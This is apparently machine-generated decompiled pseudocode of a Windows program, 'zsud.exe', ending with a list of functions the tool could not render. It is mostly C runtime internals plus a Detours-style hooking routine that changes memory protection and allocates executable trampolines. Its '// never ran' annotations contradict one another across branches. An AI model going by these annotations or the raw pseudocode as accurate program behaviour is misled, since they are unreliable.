  v4 = *(int *)(a1 + 136);
  if (v4 != 0) {
    // never ran
    _InterlockedExchangeAdd((int *)v4,-1);
  }
  v5 = a1 + 28;
  for (v6 = 6; v6 != 0; v6--) {
    // never ran
    if (*(int *)(v5 - 8) != (int)&byte_45acb4) {
      v7 = *(int *)v5;
      if (v7 != 0) {
        _InterlockedExchangeAdd((int *)v7,-1);
      }
    }
    if (*(int *)(v5 - 12) != 0) {
      v8 = *(int *)(v5 - 4);
      if (v8 != 0) {
        _InterlockedExchangeAdd((int *)v8,-1);
      }
    }
    v5 += 16;
  }
  v9 = *(int *)(a1 + 156);
  _InterlockedExchangeAdd((int *)(v9 + 176),-1);
  return a1;
}


int __cdecl sub_416206(void)
{
  int v1;
  int v2;
  int v3;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_411c4a();
  if ((*(int *)(v1 + 112) & dword_45aee0) == 0 || *(int *)(v1 + 108) == 0) {
    // never ran
    sub_412eec(12);
    v2 = sub_416286(v1 + 108, dword_45ae1c);
    sub_41627d();
  }
  else {
    // never ran
    v3 = sub_411c4a();
    v2 = *(int *)(v3 + 108);
  }
  if (v2 != 0) {
    // never ran
    return v2;
  }
  sub_411217(32);
  return v2;
}


int __cdecl sub_41627d(void)
{

  return sub_413076(12);
}


int __cdecl sub_416286(int a1, int a2)
{
  int v1;

  if (a2 == 0 || a1 == 0) {
    // never ran
    return 0;
  }
  v1 = *(int *)a1;
  if (v1 != a2) {
    // never ran
    *(int *)a1 = a2;
    sub_415f77(a2);
    if (v1 != 0) {
      sub_416166(v1);
      if (*(int *)v1 == 0 && v1 != (int)&byte_45ae20) {
        sub_41600c(v1);
      }
    }
  }
  return a2;
}


int __cdecl sub_4162ef(int a1)
{

  if (a1 == 932) {
    // never ran
    return (int)&byte_44391c;
  }
  if (a1 == 936) {
    // never ran
    return (int)&byte_443928;
  }
  if (a1 == 949) {
    // never ran
    return (int)&byte_443934;
  }
  if (a1 == 950) {
    // never ran
    return (int)&byte_443940;
  }
  return 0;
}


__int64 __cdecl sub_416397(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  unsigned __int8 v5;
  int v6;
  int v7;
  unsigned __int8 v8;

  v1 = a1 + 24;
  sub_40f1b0(v1, 0, 257);
  *(int *)(a1 + 4) = 0;
  *(int *)(a1 + 8) = 0;
  *(int *)(a1 + 540) = 0;
  *(int *)(a1 + 12) = 0;
  *(int *)(a1 + 16) = 0;
  *(int *)(a1 + 20) = 0;
  v2 = (int)&byte_45a998 - a1;
  v3 = 0;
  for (v4 = 257; v4 != 0; v4--) {
    // never ran
    v5 = *(_BYTE *)(v2 + v1);
    *(_BYTE *)v1 = v5;
    v1++;
    v3 = (unsigned int)v3 & 0xffffff00U | (unsigned int)v5;
  }
  v6 = a1 + 281;
  for (v7 = 256; v7 != 0; v7--) {
    // never ran
    v8 = *(_BYTE *)(v6 + v2);
    *(_BYTE *)v6 = v8;
    v6++;
    v3 = (unsigned int)v3 & 0xffffff00U | (unsigned int)v8;
  }
  return CONCAT44((unsigned int)v7,(unsigned int)v3);
}


int __cdecl sub_416a3a(unsigned __int8 a1, int a2)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  unsigned __int16 v1;
  int v2;
  LocalFrame frame;

  sub_40fd7d(&frame, 0, a2);
  v1 = *(_WORD *)(*(int *)(frame.f_0 + 144) + (unsigned int)a1 * 2);
  if (frame.f_c == 0) {
    // never ran
    return (unsigned __int16)(v1 & 0x8000);
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return (unsigned __int16)(v1 & 0x8000);
}


int __cdecl sub_416ba1(int a1)
{

  return sub_416a3a(a1, 0);
}


int __cdecl sub_4170e8(int a1, int a2)
{
  unsigned int v1;
  int v2;

  v1 = 0;
  while (true) {
    // never ran
    v2 = sub_40e696(a1, a2);
    if (v2 != 0 || (a2 == v2 || dword_45cba4 == 0)) {
      break;
    }
    sub_412bfd(v1);
    v1 += 1000;
    if (v1 > (unsigned int)dword_45cba4) {
      return v2;
    }
    if (v1 == -1) {
      return v2;
    }
  }
  return v2;
}


int __cdecl sub_417e8d(int a1, int a2, int a3)
{
  int v1;
  int v2;
  unsigned __int16 v3;
  int v4;
  int v5;

  if (a1 != 0 && a2 != 0) {
    // never ran
    if (a3 != 0) {
      for (v1 = a1; a2 != 0 && *(_WORD *)v1 != 0; v1 += 2) {
        a2--;
      }
      if (a2 != 0) {
        v2 = v1 - a3;
        while (a2 != 0) {
          v3 = *(_WORD *)a3;
          *(_WORD *)(v2 + a3) = v3;
          if (v3 == 0) {
            break;
          }
          a3 += 2;
          a2--;
        }
        if (a2 != 0) {
          return 0;
        }
        *(_WORD *)a1 = 0;
        v4 = sub_40f63d();
        v5 = 34;
        *(int *)v4 = v5;
        sub_40f58e();
        return (unsigned __int8)v5;
      }
    }
    *(_WORD *)a1 = 0;
  }
  v4 = sub_40f63d();
  v5 = 22;
  *(int *)v4 = v5;
  sub_40f58e();
  return (unsigned __int8)v5;
}


__int64 __cdecl sub_418180(int a1, int a2, int a3, unsigned int a4)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  int v6;
  __int64 v7;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = a2;
  while (true) {
    // never ran
    v2 = *(_DWORD *)(a3 + 8);
    v3 = *(_DWORD *)a2;
    v4 = *(_DWORD *)(a3 + 12);
    if (v4 == -2) {
      break;
    }
    if (a4 != -2 && a4 >= v4) {
      return CONCAT44(a4,(unsigned int)a3);
    }
    v5 = ((int)v2 ^ (int)v3) + (int)v4 * 12;
    *(int *)(a3 + 12) = *(int *)(v5 + 16);
    v1 = a4;
    if (*(int *)(v5 + 20) == 0) {
      v6 = v5 + 24;
      sub_41b6a5(*(int *)v6, a1, 257);
      v7 = sub_41b6c4(*(int *)v6);
      v1 = (int)((unsigned __int64)v7 >> 32);
    }
  }
  return CONCAT44((unsigned int)v1,(unsigned int)a3);
}


int __cdecl sub_418888(int a1)
{
  int v1;
  int v2;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = ((a1 & 0x1f) << 6) + *(int *)((a1 >> 5) * 4 + (int)&dword_45c820);
  if (*(int *)(v1 + 8) == 0) {
    // never ran
    sub_412eec(10);
    if (*(int *)(v1 + 8) == 0) {
      sub_412872(v1 + 12, 4000, 0);
      v2 = v1 + 8;
      (*(int *)v2)++;
    }
    sub_41890d();
  }
  EnterCriticalSection(*(int *)((a1 >> 5) * 4 + (int)&dword_45c820) + ((a1 & 0x1f) << 6) + 12);
  return 1;
}


int __cdecl sub_41890d(void)
{

  return sub_413076(10);
}


int __cdecl sub_418b45(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;

  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && dword_45e0c8 > (unsigned int)a1) {
      v1 = (a1 & 0x1f) << 6;
      v2 = *(int *)((a1 >> 5) * 4 + (int)&dword_45c820);
      if ((unsigned __int8)(*(_BYTE *)(v2 + v1 + 4) & 1) != 0) {
        return *(int *)(v2 + v1);
      }
    }
    v3 = sub_40f609();
    *(int *)v3 = 0;
    v4 = sub_40f63d();
    *(int *)v4 = 9;
    sub_40f58e();
    return -1;
  }
  v5 = sub_40f609();
  *(int *)v5 = 0;
  v6 = sub_40f63d();
  *(int *)v6 = 9;
  return -1;
}


int __cdecl sub_418d44(int a1)
{

  return LeaveCriticalSection(*(int *)((a1 >> 5) * 4 + (int)&dword_45c820) + ((a1 & 0x1f) << 6) + 12);
}


int __cdecl sub_418d6a(int a1, int a2, unsigned int a3, int a4)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  unsigned __int8 v4;
  int length;
  int v6;
  int length2;
  int v8;
  int v9;
  LocalFrame frame;

  if (a2 != 0 && a3 != 0) {
    // never ran
    if (*(_BYTE *)a2 != 0) {
      sub_40fd7d(&frame, 0, a4);
      if (*(int *)(frame.f_0 + 168) != 0) {
        v1 = sub_416a3a((unsigned int)*(_BYTE *)a2,&frame);
        if (v1 != 0) {
          v2 = frame.f_0;
          if (*(int *)(v2 + 116) >= 2) {
            v3 = *(int *)(v2 + 116);
            if ((int)a3 < v3) {
              v4 = a3 < (unsigned int)v3;
              goto LABEL_418e0c;
            }
            length = MultiByteToWideChar(*(int *)(v2 + 4), 9, a2,*(int *)(v2 + 116), a1,(unsigned int)(a1 != 0));
            v2 = frame.f_0;
            if (length != 0) {
              goto LABEL_418e14;
            }
          }
          v4 = a3 < *(_DWORD *)(v2 + 116);
LABEL_418e0c:
          if (v4 != 0 || *(_BYTE *)(a2 + 1) == 0) {
            goto LABEL_418e3c;
          }
LABEL_418e14:
          v6 = *(int *)(v2 + 116);
          goto LABEL_418e4a;
        }
        length2 = MultiByteToWideChar(*(int *)(frame.f_0 + 4), 9, a2, 1, a1,(unsigned int)(a1 != 0));
        if (length2 != 0) {
          v6 = 1;
          goto LABEL_418e4a;
        }
LABEL_418e3c:
        v8 = sub_40f63d();
        *(int *)v8 = 42;
        v6 = -1;
      }
      else {
        if (a1 != 0) {
          *(_WORD *)a1 = *(_BYTE *)a2;
        }
        v6 = 1;
      }
LABEL_418e4a:
      if (frame.f_c != 0) {
        v9 = frame.f_8 + 112;
        *(int *)v9 &= 0xfffffffdU;
      }
      return v6;
    }
    if (a1 != 0) {
      *(_WORD *)a1 = 0;
    }
  }
  return 0;
}


int __cdecl sub_418e5f(int a1, int a2, int a3)
{

  return sub_418d6a(a1, a2, a3, 0);
}


int __cdecl sub_418ec3(int a1, int a2)
{
  int v1;
  int v2;
  int var_8_1;
  _BYTE auStack_res4 [4];

  *(int *)auStack_res4 = a2;
  var_8_1 = a1;
  v1 = dword_45af90;
  if (v1 == -2) {
    // never ran
    sub_41b8aa();
    v1 = dword_45af90;
  }
  if (v1 != -1) {
    // never ran
    v2 = WriteConsoleW(v1, auStack_res4, 1,&var_8_1, 0);
    if (v2 != 0) {
      return (unsigned int)v2 & 0xffff0000U | (unsigned int)*(_WORD *)auStack_res4;
    }
  }
  return 0xffff;
}


void __cdecl sub_4191b6(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;

  if (a1 == 0) {
    // never ran
    return;
  }
  v1 = *(int *)(a1 + 12);
  if (v1 != dword_45af24) {
    // never ran
    sub_40e65e(v1);
  }
  v2 = *(int *)(a1 + 16);
  if (v2 != dword_45af28) {
    // never ran
    sub_40e65e(v2);
  }
  v3 = *(int *)(a1 + 20);
  if (v3 != dword_45af2c) {
    // never ran
    sub_40e65e(v3);
  }
  v4 = *(int *)(a1 + 24);
  if (v4 != dword_45af30) {
    // never ran
    sub_40e65e(v4);
  }
  v5 = *(int *)(a1 + 28);
  if (v5 != dword_45af34) {
    // never ran
    sub_40e65e(v5);
  }
  v6 = *(int *)(a1 + 32);
  if (v6 != dword_45af38) {
    // never ran
    sub_40e65e(v6);
  }
  v7 = *(int *)(a1 + 36);
  if (v7 != dword_45af3c) {
    // never ran
    sub_40e65e(v7);
  }
  v8 = *(int *)(a1 + 56);
  if (v8 != dword_45af50) {
    // never ran
    sub_40e65e(v8);
  }
  v9 = *(int *)(a1 + 60);
  if (v9 != dword_45af54) {
    // never ran
    sub_40e65e(v9);
  }
  v10 = *(int *)(a1 + 64);
  if (v10 != dword_45af58) {
    // never ran
    sub_40e65e(v10);
  }
  v11 = *(int *)(a1 + 68);
  if (v11 != dword_45af5c) {
    // never ran
    sub_40e65e(v11);
  }
  v12 = *(int *)(a1 + 72);
  if (v12 != dword_45af60) {
    // never ran
    sub_40e65e(v12);
  }
  v13 = *(int *)(a1 + 76);
  if (v13 == dword_45af64) {
    // never ran
    return;
  }
  sub_40e65e(v13);
  return;
}


void __cdecl sub_41968b(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;

  if (a1 == 0) {
    // never ran
    return;
  }
  v1 = *(int *)a1;
  if (v1 != dword_45af18) {
    // never ran
    sub_40e65e(v1);
  }
  v2 = *(int *)(a1 + 4);
  if (v2 != dword_45af1c) {
    // never ran
    sub_40e65e(v2);
  }
  v3 = *(int *)(a1 + 8);
  if (v3 != dword_45af20) {
    // never ran
    sub_40e65e(v3);
  }
  v4 = *(int *)(a1 + 48);
  if (v4 != dword_45af48) {
    // never ran
    sub_40e65e(v4);
  }
  v5 = *(int *)(a1 + 52);
  if (v5 == dword_45af4c) {
    // never ran
    return;
  }
  sub_40e65e(v5);
  return;
}


void __cdecl sub_419930(int a1)
{

  if (a1 == 0) {
    // never ran
    return;
  }
  sub_40e65e(*(int *)(a1 + 4));
  sub_40e65e(*(int *)(a1 + 8));
  sub_40e65e(*(int *)(a1 + 12));
  sub_40e65e(*(int *)(a1 + 16));
  sub_40e65e(*(int *)(a1 + 20));
  sub_40e65e(*(int *)(a1 + 24));
  sub_40e65e(*(int *)a1);
  sub_40e65e(*(int *)(a1 + 32));
  sub_40e65e(*(int *)(a1 + 36));
  sub_40e65e(*(int *)(a1 + 40));
  sub_40e65e(*(int *)(a1 + 44));
  sub_40e65e(*(int *)(a1 + 48));
  sub_40e65e(*(int *)(a1 + 52));
  sub_40e65e(*(int *)(a1 + 28));
  sub_40e65e(*(int *)(a1 + 56));
  sub_40e65e(*(int *)(a1 + 60));
  sub_40e65e(*(int *)(a1 + 64));
  sub_40e65e(*(int *)(a1 + 68));
  sub_40e65e(*(int *)(a1 + 72));
  sub_40e65e(*(int *)(a1 + 76));
  sub_40e65e(*(int *)(a1 + 80));
  sub_40e65e(*(int *)(a1 + 84));
  sub_40e65e(*(int *)(a1 + 88));
  sub_40e65e(*(int *)(a1 + 92));
  sub_40e65e(*(int *)(a1 + 96));
  sub_40e65e(*(int *)(a1 + 100));
  sub_40e65e(*(int *)(a1 + 104));
  sub_40e65e(*(int *)(a1 + 108));
  sub_40e65e(*(int *)(a1 + 112));
  sub_40e65e(*(int *)(a1 + 116));
  sub_40e65e(*(int *)(a1 + 120));
  sub_40e65e(*(int *)(a1 + 124));
  sub_40e65e(*(int *)(a1 + 128));
  sub_40e65e(*(int *)(a1 + 132));
  sub_40e65e(*(int *)(a1 + 136));
  sub_40e65e(*(int *)(a1 + 140));
  sub_40e65e(*(int *)(a1 + 144));
  sub_40e65e(*(int *)(a1 + 148));
  sub_40e65e(*(int *)(a1 + 152));
  sub_40e65e(*(int *)(a1 + 156));
  sub_40e65e(*(int *)(a1 + 160));
  sub_40e65e(*(int *)(a1 + 164));
  sub_40e65e(*(int *)(a1 + 168));
  sub_40e65e(*(int *)(a1 + 184));
  sub_40e65e(*(int *)(a1 + 188));
  sub_40e65e(*(int *)(a1 + 192));
  sub_40e65e(*(int *)(a1 + 196));
  sub_40e65e(*(int *)(a1 + 200));
  sub_40e65e(*(int *)(a1 + 204));
  sub_40e65e(*(int *)(a1 + 180));
  sub_40e65e(*(int *)(a1 + 212));
  sub_40e65e(*(int *)(a1 + 216));
  sub_40e65e(*(int *)(a1 + 220));
  sub_40e65e(*(int *)(a1 + 224));
  sub_40e65e(*(int *)(a1 + 228));
  sub_40e65e(*(int *)(a1 + 232));
  sub_40e65e(*(int *)(a1 + 208));
  sub_40e65e(*(int *)(a1 + 236));
  sub_40e65e(*(int *)(a1 + 240));
  sub_40e65e(*(int *)(a1 + 244));
  sub_40e65e(*(int *)(a1 + 248));
  sub_40e65e(*(int *)(a1 + 252));
  sub_40e65e(*(int *)(a1 + 256));
  sub_40e65e(*(int *)(a1 + 260));
  sub_40e65e(*(int *)(a1 + 264));
  sub_40e65e(*(int *)(a1 + 268));
  sub_40e65e(*(int *)(a1 + 272));
  sub_40e65e(*(int *)(a1 + 276));
  sub_40e65e(*(int *)(a1 + 280));
  sub_40e65e(*(int *)(a1 + 284));
  sub_40e65e(*(int *)(a1 + 288));
  sub_40e65e(*(int *)(a1 + 292));
  sub_40e65e(*(int *)(a1 + 296));
  sub_40e65e(*(int *)(a1 + 300));
  sub_40e65e(*(int *)(a1 + 304));
  sub_40e65e(*(int *)(a1 + 308));
  sub_40e65e(*(int *)(a1 + 312));
  sub_40e65e(*(int *)(a1 + 316));
  sub_40e65e(*(int *)(a1 + 320));
  sub_40e65e(*(int *)(a1 + 324));
  sub_40e65e(*(int *)(a1 + 328));
  sub_40e65e(*(int *)(a1 + 332));
  sub_40e65e(*(int *)(a1 + 336));
  sub_40e65e(*(int *)(a1 + 340));
  sub_40e65e(*(int *)(a1 + 344));
  sub_40e65e(*(int *)(a1 + 348));
  sub_40e65e(*(int *)(a1 + 352));
  return;
}


int __cdecl sub_41b23b(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;

  v1 = 227;
  v2 = 0;
  while (v2 <= v1) {
    // never ran
    v3 = (v1 + v2) / 2;
    v4 = sub_41b51b(a1,*(int *)(v3 * 8 + (int)&off_444c80), 85);
    if (v4 == 0) {
      return *(int *)(v3 * 8 + (int)&dword_444c84);
    }
    if (v4 > -1) {
      v2 = v3 + 1;
    }
    else {
      v1 = v3 - 1;
    }
  }
  return -1;
}


int __cdecl sub_41b351(int a1)
{
  int v1;

  if (a1 == 0) {
    // never ran
    return 0;
  }
  v1 = sub_41b23b(a1);
  if (v1 < 0 || (unsigned int)v1 > 227) {
    // never ran
    return 0;
  }
  return *(int *)(v1 * 8 + (int)&dword_444560);
}


int __cdecl sub_41b51b(int a1, int a2, int a3)
{
  int v1;
  unsigned __int16 v2;
  unsigned __int16 v3;
  unsigned __int16 v4;

  if (a3 == 0) {
    // never ran
    return 0;
  }
  v1 = a1 - a2;
  do {
    // never ran
    v2 = *(_WORD *)(v1 + a2);
    if (v2 >= 65) {
      v3 = *(_WORD *)(v1 + a2);
      if (v3 <= 90) {
        v2 = (unsigned __int16)(v3 + 32);
      }
    }
    v4 = *(_WORD *)a2;
    if (v4 >= 65 && v4 <= 90) {
      v4 += 32;
    }
    a3--;
    a2 += 2;
  } while (a3 != 0 && (v2 != 0 && v2 == v4));
  return (unsigned int)v2 - (unsigned int)v4;
}


void __cdecl sub_41b6a5(int a1, int a2, int a3)
{

  dword_45af88 = a3;
  dword_45af84 = a1;
  dword_45af8c = a2;
  return;
}


__int64 __cdecl sub_41b6c4(int a1)
{

  return (*(code *)a1)();
}


int __cdecl sub_41b8aa(void)
{
  int file_handle;

  file_handle = CreateFileW(&byte_4465d8, 0x40000000, 3, 0, 3, 0, 0);
  dword_45af90 = file_handle;
  return file_handle;
}


__int64 __cdecl sub_427fbb(unsigned int a1)
{
  unsigned __int64 v1;
  int v2;
  int v3;

  if ((a1 & 0x10) == 0) {
    // never ran
    v1 = 0x300000000000000ULL;
  }
  else {
    // never ran
    v1 = 0x300000000000080ULL;
  }
  if ((a1 & 8) != 0) {
    // never ran
    v1 |= 512;
  }
  if ((a1 & 4) != 0) {
    // never ran
    v1 |= 1024;
  }
  if ((a1 & 2) != 0) {
    // never ran
    v1 |= 2048;
  }
  if ((a1 & 1) != 0) {
    // never ran
    v1 |= 4096;
  }
  if ((a1 & 0x80000) != 0) {
    // never ran
    v1 |= 256;
  }
  v2 = (int)a1 & 0x300;
  if (v2 != 0) {
    // never ran
    if (v2 == 256) {
      v1 |= 8192;
    }
    else if (v2 == 512) {
      v1 |= 16384;
    }
    else if (v2 == 768) {
      v1 |= 0x6000;
    }
  }
  v3 = (int)a1 & 0x3000000;
  if (v3 == 16777216) {
    // never ran
    return v1 | 0x8040;
  }
  if (v3 == 33554432) {
    // never ran
    return v1 | 0x40;
  }
  if (v3 != 0x3000000) {
    // never ran
    return v1;
  }
  return v1 | 0x8000;
}


__int64 __cdecl sub_4288a9(unsigned int a1)
{
  unsigned int v1;
  int v2;
  int v3;

  if ((a1 & 0x10) == 0) {
    // never ran
    v1 = 0;
  }
  else {
    // never ran
    v1 = 1;
  }
  if ((a1 & 8) != 0) {
    // never ran
    v1 |= 4;
  }
  if ((a1 & 4) != 0) {
    // never ran
    v1 |= 8;
  }
  if ((a1 & 2) != 0) {
    // never ran
    v1 |= 16;
  }
  if ((a1 & 1) != 0) {
    // never ran
    v1 |= 32;
  }
  if ((a1 & 0x80000) != 0) {
    // never ran
    v1 |= 2;
  }
  v2 = (int)a1 & 0x300;
  if (v2 != 0) {
    // never ran
    if (v2 == 256) {
      v1 |= 1024;
    }
    else if (v2 == 512) {
      v1 |= 2048;
    }
    else if (v2 == 768) {
      v1 |= 3072;
    }
  }
  v3 = (int)a1 & 0x30000;
  if (v3 == 0) {
    // never ran
    v1 |= 768;
  }
  else {
    // never ran
    if (v3 == 65536) {
      v1 |= 512;
    }
  }
  if ((a1 & 0x40000) == 0) {
    // never ran
    return CONCAT44((unsigned int)v3, v1);
  }
  return CONCAT44((unsigned int)v3, v1 | 0x1000);
}


int __cdecl sub_428b3f(unsigned int a1)
{
  int v1;
  int var_14 [2];

  // right only while nothing it calls raises an exception: what it does then is not written
  var_14[1] = (int)sub_412d50;
  var_14[0] = __readfsdword(0);
  if (dword_45c1b0 < 1) {
    // never ran
    return (int)var_14;
  }
  if ((a1 & 0x40) == 0 || dword_45b2c8 == 0) {
    // never ran
    v1 = (int)((int)a1 & 0xffffffbfU);
    _mm_setcsr(v1);
    return v1;
  }
  _mm_setcsr(a1);
  return a1;
}


int __cdecl sub_428c90(int a1, int a2)
{
  unsigned int index;

  for (index = 0; index <= 7; index++) {
    // never ran
    if ((unsigned int)(unsigned __int8)(*(_BYTE *)(a1 + index + 56) & 7) == a2) {
      return (unsigned __int8)(*(_BYTE *)(a1 + index + 56) >> 3);
    }
  }
  return 0;
}


void __cdecl sub_428ce0(int a1, unsigned __int8 a2)
{
  unsigned int index;

  for (index = 0; index <= 7; index++) {
    // never ran
    if ((unsigned __int8)(*(_BYTE *)(a1 + index + 56) >> 3) == a2) {
      return;
    }
  }
  return;
}


int __cdecl sub_428e00(int a1, unsigned int a2)
{
  int v1;
  unsigned int v2;
  int v3;
  int v4;
  int v5;
  int var_28 [9];

  v1 = sub_428f00(a1);
  var_28[8] = v1;
  while (true) {
    // never ran
    v2 = (unsigned int)var_28[8];
    if (a2 <= v2) {
      break;
    }
    if (v2 < 0x50000000 || v2 > 0x80000000U) {
      sub_40f1b0(var_28, 0, 28);
      v3 = VirtualQuery(var_28[8], var_28, 28);
      if (v3 == 0) {
        break;
      }
      if (var_28[4] != 65536 || (unsigned int)var_28[3] < 65536) {
        v4 = sub_428f00(var_28[0] + var_28[3]);
        var_28[8] = v4;
      }
      else {
        v5 = VirtualAlloc(var_28[8], 65536, 0x3000, 64);
        var_28[7] = v5;
        if (v5 != 0) {
          return v5;
        }
        var_28[8] += 65536;
      }
    }
    else {
      var_28[8] = -0x7fff0000;
    }
  }
  return 0;
}


int __cdecl sub_428f00(int a1)
{

  if ((unsigned __int16)a1 == 0) {
    // never ran
    return a1;
  }
  return a1 + (65536 - (unsigned int)(unsigned __int16)a1);
}


int __cdecl sub_4293a0(unsigned int a1)
{
  int v1;

  sub_40f1b0(a1, 0, 72);
  v1 = (int)((int)a1 & 0xffff0000U) + 8;
  *(int *)(a1 + 64) = *(int *)v1;
  *(_DWORD *)v1 = a1;
  return a1;
}


int __cdecl sub_4293e0(void)
{
  int v1;
  int v2;
  int v3;
  int v4;

  v1 = dword_45cc18[0];
  v2 = (int)&dword_45cc18;
  while (*(int *)v2 != 0) {
    // never ran
    v3 = *(int *)v2;
    v4 = sub_429630(v3);
    if (v4 == 0) {
      v2 = v3 + 4;
      v1 = v2;
    }
    else {
      *(int *)v2 = *(int *)(v3 + 4);
      v1 = VirtualFree(v3, 0, 32768);
      dword_45cc1c = 0;
    }
  }
  return v1;
}


int __cdecl sub_4294c0(int a1)
{

  if (*(_BYTE *)a1 != 144) {
    // never ran
    return 0;
  }
  return 1;
}


int __cdecl sub_429630(unsigned int a1)
{
  unsigned int v1;
  unsigned int index;

  if (*(int *)a1 != 0x52727464) {
    // never ran
    return 0;
  }
  v1 = a1 + 65536;
  for (index = 0; index <= 908; index++) {
    // never ran
    if (*(int *)(a1 + index * 72 + 136) != 0 && (a1 > *(_DWORD *)(a1 + index * 72 + 136) || *(_DWORD *)(a1 + index * 72 + 136) >= v1)) {
      return 0;
    }
  }
  return 1;
}


int __stdcall sub_429d00(int a1, int a2)
{
  int thread_id;
  int v2;
  int v3;
  int v4;
  int v5;
  unsigned __int8 v6;
  int v7;
  int v8;
  int error_code;
  int v10;
  int var_1C_1 [6];

  var_1C_1[4] = 0;
  thread_id = GetCurrentThreadId();
  if (unk_45cc04 != thread_id) {
    // never ran
    return 4317;
  }
  if (dword_45cc08 != 0) {
    // never ran
    return dword_45cc08;
  }
  if (a1 == 0) {
    // never ran
    return 6;
  }
  if (*(int *)a1 != 0) {
    // never ran
    v2 = sub_42b264(24);
    var_1C_1[5] = v2;
    if (v2 != 0) {
      v3 = sub_429ce0(*(int *)a1, 0);
      var_1C_1[2] = v3;
      v4 = sub_429ce0(a2, 0);
      v5 = var_1C_1[2];
      v6 = *(_BYTE *)(v5 + 54);
      var_1C_1[3] = v6;
      v7 = *(int *)(v5 + 64) - v6;
      var_1C_1[1] = v7;
      if (v6 == 0 || v6 > 30) {
        var_1C_1[4] = 9;
        if (dword_45cbfc != 0) {
          goto LABEL_429d9a;
        }
      }
      else if (*(int *)(v5 + 68) == v4) {
        var_1C_1[0] = 0;
        v8 = VirtualProtect(v7,(unsigned int)v6, 64, var_1C_1);
        if (v8 != 0) {
          *(int *)(var_1C_1[5] + 4) = 1;
          *(int *)(var_1C_1[5] + 8) = a1;
          *(int *)(var_1C_1[5] + 16) = var_1C_1[2];
          *(int *)(var_1C_1[5] + 12) = var_1C_1[1];
          *(int *)(var_1C_1[5] + 20) = var_1C_1[0];
          *(int *)var_1C_1[5] = dword_45cc14;
          dword_45cc14 = var_1C_1[5];
          return 0;
        }
        error_code = GetLastError();
        var_1C_1[4] = error_code;
      }
      else {
        var_1C_1[4] = 9;
        if (dword_45cbfc != 0) {
          goto LABEL_429d9a;
        }
      }
    }
    else {
      var_1C_1[4] = 8;
    }
    dword_45cc08 = var_1C_1[4];
LABEL_429d9a:
    v10 = var_1C_1[5];
    if (v10 != 0) {
      sub_42b2da(v10);
      var_1C_1[5] = 0;
    }
    dword_45cc0c = a1;
    return var_1C_1[4];
  }
  var_1C_1[4] = 6;
  dword_45cc08 = 6;
  dword_45cc0c = a1;
  return 6;
}


int __cdecl sub_429f10(void)
{
  int thread_id;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int var_20 [7];

  thread_id = GetCurrentThreadId();
  if (unk_45cc04 != thread_id) {
    // never ran
    return 4317;
  }
  var_20[6] = dword_45cc14;
  while (true) {
    // never ran
    v2 = var_20[6];
    if (v2 == 0) {
      break;
    }
    VirtualProtect(*(int *)(v2 + 12),(unsigned int)*(_BYTE *)(*(int *)(v2 + 16) + 54),*(int *)(v2 + 20), var_20);
    v3 = var_20[6];
    if (*(int *)(v3 + 4) == 0 && *(int *)(v3 + 16) != 0) {
      sub_4293a0(*(int *)(v3 + 16));
      *(int *)(var_20[6] + 16) = 0;
    }
    v4 = var_20[6];
    var_20[3] = *(int *)v4;
    var_20[4] = v4;
    sub_42b2da(v4);
    var_20[6] = var_20[3];
  }
  dword_45cc14 = 0;
  sub_4296c0();
  var_20[5] = dword_45cc10;
  while (true) {
    // never ran
    v5 = var_20[5];
    if (v5 == 0) {
      break;
    }
    ResumeThread(*(int *)(v5 + 4));
    v6 = var_20[5];
    var_20[1] = *(int *)v6;
    var_20[2] = v6;
    sub_42b2da(v6);
    var_20[5] = var_20[1];
  }
  dword_45cc10 = 0;
  unk_45cc04 = 0;
  return 0;
}


int __fastcall sub_42b3a8(int a1, int a2, int a3, int a4)
{

  *(int *)a1 = (int)&off_44867c;
  *(int *)(a1 + 4) = *(int *)a3;
  *(_BYTE *)(a1 + 8) = 0;
  return a1;
}


int __stdcall sub_42b551(int a1, int a2)
{
  int v1;
  int v2;
  int var_24_1 [8];

  rep_movsd(var_24_1,(int)&byte_4486bc, 32);
  if (a2 != 0 && (unsigned __int8)(*(_BYTE *)a2 & 0x10) != 0) {
    // never ran
    v1 = *(int *)a1 - 4;
    v2 = *(int *)v1;
    a2 = *(int *)(v2 + 24);
    (*(unsigned __int64 (__fastcall *)(int, int, int))*(int *)(v2 + 32))(v1, 0, v1);
  }
  var_24_1[6] = a1;
  var_24_1[7] = a2;
  if (a2 != 0 && (unsigned __int8)(*(_BYTE *)a2 & 8) != 0) {
    // never ran
    var_24_1[5] = 0x1994000;
  }
  return RaiseException(var_24_1[0], var_24_1[1], var_24_1[4],(int)var_24_1 + 0x14);
}

// machine code of zsud.exe: 224 written of 305
//   not written: sub_1064: a call through an address, with a stack whose size is computed
//   not written: sub_10e1: a call through an address, with a stack whose size is computed
//   not written: sub_114a: a call through an address, with a stack whose size is computed
//   not written: sub_3660: a call through an address, with a stack whose size is computed
//   not written: sub_8e20: a call through an address, with a stack whose size is computed
//   not written: sub_e930: it jumps to an address that is computed
//   not written: sub_f240: a function that opens the stack and does not come back after its call
//   not written: sub_11251: a call to a function that is not read: 139988
//   not written: sub_11e17: a function that opens the stack and does not come back after its call
//   not written: sub_28266: a rounding of the floating point numbers that is computed
//   not written: sub_294f0: an address of the stack that was not seen as such: -88
//   not written: sub_298e0: it reads or writes past a variable of the stack, at 0x429ae2
//   not written: sub_2a0a0: a value nobody can tell (a register left by a call)
//   not written: sub_2ae30: a call through an address that may take ecx or edx
